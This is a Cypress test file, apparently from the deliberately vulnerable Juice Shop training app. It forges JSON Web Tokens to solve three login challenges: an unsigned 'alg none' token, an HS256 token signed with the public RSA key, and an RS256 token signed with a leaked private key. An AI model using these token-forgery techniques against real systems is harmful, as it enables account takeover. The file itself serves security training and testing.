describe('/', () => {
  describe('challenge "jwtUnsignedChallenge"', () => {
    it('should accept an unsigned token with email jwtn3d@juice-sh.op in the payload ', () => {
      cy.window().then((win) => {
        const h = win.btoa(JSON.stringify({ alg: 'none', typ: 'JWT' })).replace(/=/g, '')
        const p = win.btoa(JSON.stringify({ data: { email: 'jwtn3d@juice-sh.op' }, iat: 1508639612, exp: 9999999999 })).replace(/=/g, '')
        win.localStorage.setItem('token', `${h}.${p}.`)
      })
      cy.visit('/')
      cy.expectChallengeSolved({ challenge: 'Unsigned JWT' })
    })
  })

  describe('challenge "jwtForgedChallenge"', () => {
    it('should accept a token HMAC-signed with public RSA key with email rsa_lord@juice-sh.op in the payload ', () => {
      cy.task('isWindows').then((isWindows) => {
        if (!isWindows) {
          cy.window().then((win) => {
            const h = win.btoa(JSON.stringify({ typ: 'JWT', alg: 'HS256' })).replace(/=/g, '')
            const p = win.btoa(JSON.stringify({ data: { email: 'rsa_lord@juice-sh.op' }, iat: 1583037711 })).replace(/=/g, '')
            const s = ['gShXDT5TrE5736mpIb', 'fVDEcQbLfteJaQUG7Z', '0PH8Xc8'].join('')
            win.localStorage.setItem('token', `${h}.${p}.${s}`)
          })
          cy.visit('/#/')

          cy.expectChallengeSolved({ challenge: 'Forged Signed JWT' })
        }
      })
    })
  })

  describe('challenge "iacLeakedKeyChallenge"', () => {
    it('should accept an RS256-signed token with email cloud-admin@juice-sh.op using the leaked private key', () => {
      cy.window().then((win) => {
        const h = win.btoa(JSON.stringify({ typ: 'JWT', alg: 'RS256' })).replace(/=/g, '')
        const p = win.btoa(JSON.stringify({ data: { email: 'cloud-admin@juice-sh.op' }, iat: 1783587075 })).replace(/=/g, '')
        const s = [
          'o1ghEUyLemmv982A2CW_w_RLh9FDYOx1GxU-_GeyEwfO8vBKIa-Ubh1bmdmP_',
          'WmySrekzy_0zfII-wjmj_e_6hKvZz0IDR_EyfDjCmYVzu8YdgQSNNZXu3_',
          'kLdXEKjJirXU5bPUdUIiR2GoMcOAXQouna3RAn4rkR90rDJeNblU'
        ].join('')
        win.localStorage.setItem('token', `${h}.${p}.${s}`)
      })
      cy.visit('/#/')
      cy.expectChallengeSolved({ challenge: 'Login Cloud Admin' })
    })
  })
})
